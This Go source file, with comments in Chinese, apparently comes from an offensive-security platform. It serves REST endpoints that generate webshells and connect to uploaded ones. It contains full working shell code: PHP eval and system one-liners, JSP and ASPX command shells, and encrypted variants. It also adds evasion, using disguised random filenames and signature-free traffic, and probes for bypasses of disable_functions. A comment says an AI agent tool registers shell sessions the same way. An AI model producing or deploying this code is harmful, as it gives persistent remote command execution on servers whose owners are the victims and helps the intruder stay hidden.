// webshell.go 给「功能 → WebShell」页提供两个人工通道 REST:
//
//  1. GET /api/webshell/payload —— 按语言渲染马体(php/phpcmd/jsp/aspx 明文,
//     phpenc/jspenc 复用 session.GenerateShell 的加密马),供页面复制/下载;
//  2. POST /api/sessions/connect —— 输入 URL + 类型 + 密码(或加密马密钥),现场
//     探测马型并登记为平台会话,成功即可在页面上直接执行命令、浏览文件。
//
// 与 agent 的 register_session 工具同源(同一套 session.Probe/ProbeEnc 与落库),
// 区别只在入口:那边是模型调用,这边是已登录操作者的人工通道,审计走 [intranet]。
package server

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net/http"
	"strings"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/session"
)

// payloadSpec 是一种可生成马体的静态描述。
type payloadSpec struct {
	Lang     string // 页面下拉值
	Label    string // 人类可读名称
	Filename string // 扩展名
	Kind     string // 明文：eval / cmd；加密：enc
	Desc     string
}

var webshellPayloads = []payloadSpec{
	{"php", "PHP 一句话（eval）", "php", "eval", "POST 参数当 PHP 代码执行，最通用；目标需未禁用 eval"},
	{"phpcmd", "PHP 命令马（system）", "php", "cmd", "POST 参数直接当 shell 命令执行并回显，不走 eval，绕 disable_functions 中的 eval 类限制"},
	{"jsp", "JSP 命令马", "jsp", "cmd", "Tomcat/Java 容器；/bin/sh -c 执行 POST 参数"},
	{"aspx", "ASPX 命令马", "aspx", "cmd", "IIS/.NET；cmd.exe /c 执行 POST 参数"},
	{"phpenc", "PHP 加密马（AES）", "php", "enc", "全密文通信、每份独立随机密钥、标识符随机化，流量无明显特征"},
	{"jspenc", "JSP 加密马（AES）", "jsp", "enc", "同上，Java 容器版"},
}

func findPayloadSpec(lang string) (payloadSpec, bool) {
	for _, p := range webshellPayloads {
		if p.Lang == lang {
			return p, true
		}
	}
	return payloadSpec{}, false
}

// pgListWebshellPayloads 返回可选类型清单 + 每种的一句话说明。
func (s *Server) pgListWebshellPayloads(w http.ResponseWriter, r *http.Request) {
	items := make([]map[string]any, 0, len(webshellPayloads))
	for _, p := range webshellPayloads {
		items = append(items, map[string]any{
			"lang": p.Lang, "label": p.Label, "kind": p.Kind, "ext": p.Filename, "desc": p.Desc,
		})
	}
	writeJSON(w, 200, map[string]any{"items": items})
}

// pgWebshellPayload 渲染一份马体。
//
// 参数：lang（必填）、password（POST 字段名，默认 cmd）、obfuscate（仅 phpenc 生效）。
// 返回：lang（实际登记用值）、filename、content、key_b64（仅加密马）、masked_password。
func (s *Server) pgWebshellPayload(w http.ResponseWriter, r *http.Request) {
	q := r.URL.Query()
	lang := strings.ToLower(strings.TrimSpace(q.Get("lang")))
	spec, ok := findPayloadSpec(lang)
	if !ok {
		writeErr(w, 400, "不支持的语言："+lang+"（可选 php/phpcmd/jsp/aspx/phpenc/jspenc）")
		return
	}
	obfuscate := q.Get("obfuscate") == "1" || strings.EqualFold(q.Get("obfuscate"), "true")

	// 加密马：密钥由后端生成，随马体一起下发；登记时必须原样带上。
	if strings.HasSuffix(lang, "enc") {
		base := strings.TrimSuffix(lang, "enc")
		gen, err := session.GenerateShell(base, obfuscate, "manual")
		if err != nil {
			writeErr(w, 500, "马体生成失败："+err.Error())
			return
		}
		writeJSON(w, 200, map[string]any{
			"lang": gen.Lang, "label": spec.Label, "kind": "enc",
			"filename": gen.Filename, "content": gen.Content,
			"key_b64": gen.KeyB64, "key_digest": gen.KeyDigest, "mode": gen.Mode,
			"hint": "上传后连接时把 key_b64 填进「密钥」栏，类型选 " + gen.Lang + "。",
		})
		return
	}

	password := strings.TrimSpace(q.Get("password"))
	if password == "" {
		password = "cmd"
	}
	// 密码会写进马体源码，限制成安全字符集，避免把引号/换行注入进代码语法。
	for _, c := range password {
		if !(c == '_' || c == '-' || (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9')) {
			writeErr(w, 400, "密码只能包含字母、数字、下划线和短横线")
			return
		}
	}
	if len(password) > 64 {
		writeErr(w, 400, "密码最长 64 个字符")
		return
	}
	content, filename := renderPlainShell(lang, password)
	writeJSON(w, 200, map[string]any{
		"lang": lang, "label": spec.Label, "kind": spec.Kind,
		"filename": filename, "content": content,
		"password": password,
		"hint":     "上传后连接时把该密码填进「密码」栏，类型选 " + lang + "。",
	})
}

// renderPlainShell 按语言渲染明文马体。filename 带随机段，避免固定文件名被拦。
func renderPlainShell(lang, password string) (content, filename string) {
	var b [3]byte
	_, _ = rand.Read(b[:])
	suffix := hex.EncodeToString(b[:])
	switch lang {
	case "php":
		content = "<?php @eval($_POST['" + password + "']);?>"
		filename = "cache_" + suffix + ".php"
	case "phpcmd":
		content = "<?php @system($_POST['" + password + "']);?>"
		filename = "sys_" + suffix + ".php"
	case "jsp":
		content = strings.ReplaceAll(jspShellTemplate, shellParamToken, password)
		filename = "img_" + suffix + ".jsp"
	case "aspx":
		content = strings.ReplaceAll(aspxShellTemplate, shellParamToken, password)
		filename = "conf_" + suffix + ".aspx"
	}
	return content, filename
}

// shellParamToken 是模板里的参数名占位符。用字符串替换而不是 fmt.Sprintf：
// JSP/ASPX 源码里有大量 % 字符（<%@ %%>），Sprintf 会把它们当动词解析。
const shellParamToken = "__ARTEX_PARAM__"

// jspShellTemplate 与 aspxShellTemplate 是极简命令马：POST 参数当 shell 命令，
// 合并 stderr 回显。
const jspShellTemplate = `<%@ page import="java.io.*" %>
<% String c = request.getParameter("__ARTEX_PARAM__");
   if (c != null) {
     Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",c});
     InputStream in = p.getInputStream();
     byte[] buf = new byte[8192]; int n;
     while ((n = in.read(buf)) != -1) { out.write(new String(buf, 0, n)); }
     in = p.getErrorStream();
     while ((n = in.read(buf)) != -1) { out.write(new String(buf, 0, n)); }
   } %>`

const aspxShellTemplate = `<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
  void Page_Load(object sender, EventArgs e) {
    string c = Request["__ARTEX_PARAM__"];
    if (c != null) {
      Response.ContentType = "text/plain";
      ProcessStartInfo psi = new ProcessStartInfo("cmd.exe", "/c " + c);
      psi.RedirectStandardOutput = true;
      psi.RedirectStandardError = true;
      psi.UseShellExecute = false;
      psi.CreateNoWindow = true;
      Process p = Process.Start(psi);
      Response.Write(p.StandardOutput.ReadToEnd());
      Response.Write(p.StandardError.ReadToEnd());
      p.WaitForExit();
    }
  }
</script>`

// pgConnectWebshell 探测并登记一个已有 webshell 为平台会话。
//
// 请求：{url, password?, lang?, secret?}；lang 省略 = auto（明文自动判型）。
// 响应：会话投影（同 GET /api/sessions 的 items 结构）+ 探测结论。
func (s *Server) pgConnectWebshell(w http.ResponseWriter, r *http.Request) {
	if !s.intranetSessionsReady(w) {
		return
	}
	var a struct {
		URL      string `json:"url"`
		Password string `json:"password"`
		Lang     string `json:"lang"`
		Secret   string `json:"secret"`
	}
	if err := json.NewDecoder(r.Body).Decode(&a); err != nil {
		writeErr(w, 400, "请求体 JSON 解析失败: "+err.Error())
		return
	}
	a.URL = strings.TrimSpace(a.URL)
	if a.URL == "" {
		writeErr(w, 400, "url 必填")
		return
	}
	a.Lang = strings.ToLower(strings.TrimSpace(a.Lang))
	if a.Lang == "" {
		a.Lang = "auto"
	}

	rec, info, err := s.registerHTTPSession(r.Context(), a.URL, a.Password, a.Lang, a.Secret)
	if err != nil {
		s.auditIntranet(r, "webshell_connect url=%q lang=%s 失败: %v", a.URL, a.Lang, err)
		writeErr(w, 502, err.Error())
		return
	}
	s.auditIntranet(r, "webshell_connect url=%q lang=%s session=%d kind=%s",
		a.URL, a.Lang, rec.ID, rec.Kind)
	out := sessionItem(rec)
	out["probe"] = map[string]any{
		"kind": info.Kind, "lang": info.Lang, "variant": info.Variant,
		"funcs": info.Funcs, "platform": info.Platform,
		"disable_functions": info.DisableFunctions, "bypass": info.Bypass,
		"bypass_note": info.BypassNote,
	}
	out["shell_type"] = shellTypeLabel(info)
	out["message"] = registerMessage(info)
	writeJSON(w, 200, out)
}

// registerHTTPSession 是人工通道的连接实现：探测马型 → 落库 → 加入注册表 →
// 登记宿主资产。逻辑与 agent 的 register_session 工具一致（同一套 Probe/ProbeEnc），
// 供 REST 复用。
func (s *Server) registerHTTPSession(ctx context.Context, rawURL, password, lang, secret string) (*db.SessionRecord, session.ProbeInfo, error) {
	var sh *session.HTTPShell
	var info session.ProbeInfo
	var err error
	if lang == "phpenc" || lang == "jspenc" {
		key := strings.TrimSpace(secret)
		if key == "" {
			key = strings.TrimSpace(password) // 页面把密钥填进「密码」栏时也接受
		}
		if key == "" {
			return nil, info, fmt.Errorf("加密马（%s）需要密钥：请把生成马体时返回的 key_b64 填进「密钥」栏", lang)
		}
		sh, info, err = session.ProbeEnc(ctx, rawURL, lang, key)
	} else {
		sh, info, err = session.Probe(ctx, rawURL, password, lang)
	}
	if err != nil {
		return nil, info, fmt.Errorf("探测失败：%w", err)
	}
	encSecret, _ := json.Marshal(sh.Secret())
	rec := &db.SessionRecord{
		Kind: info.Kind, URL: rawURL, Secret: encSecret, Lang: info.Lang,
		Status: db.SessionAlive,
	}
	id, err := s.sessStore.Create(ctx, rec)
	if err != nil {
		return nil, info, fmt.Errorf("会话落库失败：%w", err)
	}
	sh.SetID(id)
	s.sessReg.Add(sh)
	rec.ID = id
	if s.m.Assets() != nil {
		if aid, aerr := s.m.Assets().UpsertEndpoint(db.UpsertEndpointReq{URL: rawURL, Method: "POST"}); aerr == nil {
			rec.HostAssetID = aid
			s.sessStore.SetHostAsset(ctx, id, aid)
		}
	}
	return rec, info, nil
}
